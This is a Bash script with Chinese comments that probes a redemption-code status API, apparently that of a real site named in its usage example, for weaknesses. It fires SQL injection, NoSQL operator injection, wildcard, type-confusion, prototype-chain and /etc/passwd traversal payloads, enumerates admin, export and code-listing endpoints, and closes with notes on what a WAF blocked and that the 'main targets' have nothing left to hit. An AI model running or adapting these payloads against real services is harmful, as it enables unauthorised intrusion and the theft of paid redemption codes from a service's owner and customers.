#!/bin/bash
# 兑换码存在性 oracle 八轴判死脚本（模板）
# 用法: ./oracle8.sh https://target/api/status q
BASE="$1"   # 如 https://gptplus.cv/api/status
KEY="${2:-q}"  # 参数名，如 q 或 code
UA='Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 Chrome/131.0.0.0 Safari/537.36'

p(){ # $1=描述 $2=json载荷
  printf '%-34s ' "$1"
  curl -k -s --noproxy '*' -m 20 -A "$UA" -H 'Content-Type: application/json' \
    -X POST "$BASE" --data-binary "$2" -w ' [HTTP=%{http_code} LEN=%{size_download}]\n' | tr -d '\n'; echo
  sleep 2.8   # 尊重 19 发/窗口限速
}

echo '### 0 基线'
p 'baseline' "{\"$KEY\":\"x\"}"

echo '### 1 SQLi（先看是否被宝塔 WAF 403/1200B 整体拦）'
p 'sqli or'    "{\"$KEY\":\"x' OR '1'='1\"}"
p 'sqli dq-or' "{\"$KEY\":\"x\\\" OR \\\"1\\\"=\\\"1\"}"
p 'sqli union' "{\"$KEY\":\"x' UNION SELECT 1--\"}"
p 'sqli sleep' "{\"$KEY\":\"1 AND SLEEP(3)\"}"
p 'sqli unicode'"{\"$KEY\":\"x\\u0027 OR \\u00271\\u0027=\\u00271\"}"

echo '### 2 NoSQL 操作符'
p 'nosql ne'    "{\"$KEY\":{\"\$ne\":null}}"
p 'nosql gt'    "{\"$KEY\":{\"\$gt\":\"\"}}"
p 'nosql regex' "{\"$KEY\":{\"\$regex\":\".*\"}}"
p 'nosql exists'"{\"$KEY\":{\"\$exists\":true}}"

echo '### 3 通配'
for w in '.*' '.+' '.' '..' '?' '+*' '%' '%%' '_' '____'; do
  p "wild $w" "{\"$KEY\":\"$w\"}"
done

echo '### 4 类型混淆'
p 'num'  "{\"$KEY\":123}"
p 'bool' "{\"$KEY\":true}"
p 'null' "{\"$KEY\":null}"

echo '### 5 原型链'
for k in __proto__ constructor toString hasOwnProperty valueOf; do
  p "proto $k" "{\"$KEY\":\"$k\"}"
done

echo '### 6 路径穿越'
p 'traversal' "{\"$KEY\":\"..%2f..%2fetc%2fpasswd\"}"

echo '### 7 方法'
curl -k -s --noproxy '*' -m 15 -A "$UA" -o /dev/null -w 'GET same path [HTTP=%{http_code} LEN=%{size_download}]\n' "$BASE?${KEY}=x"

echo '### 8 端点横向'
ROOT=$(echo "$BASE" | sed 's#/api/.*#/api#')
for e in admin admin/codes codes codes/list export config metrics stats logs debug info version list batch search query lookup check redemptions genRedemption getRedemptionList; do
  for m in GET POST; do
    if [ "$m" = GET ]; then
      r=$(curl -k -s --noproxy '*' -m 10 -A "$UA" -o /dev/null -w '%{http_code} %{size_download}' "$ROOT/$e")
    else
      r=$(curl -k -s --noproxy '*' -m 10 -A "$UA" -H 'Content-Type: application/json' -X POST "$ROOT/$e" --data-binary '{}' -o /dev/null -w '%{http_code} %{size_download}')
    fi
    case "$r" in 404*) ;; *) echo "  $r  $m /api/$e";; esac
    sleep 1.2
  done
done

echo '### 判读'
echo 'SQLi 全 403/1200B + 页脚版本号 → 宝塔 WAF 边缘拦死，注入轴关闭'
echo 'NoSQL 全 invalid_code 400 → 对象被格式白名单挡在查询层外'
echo '通配全 found:false → 精确等值，不扩大结果集'
echo 'GET 404/13 → 只注册 POST'
echo '端点横向只有 health 存活 → 无后台/批量/导出面，四个主目标在该资产无接口可打'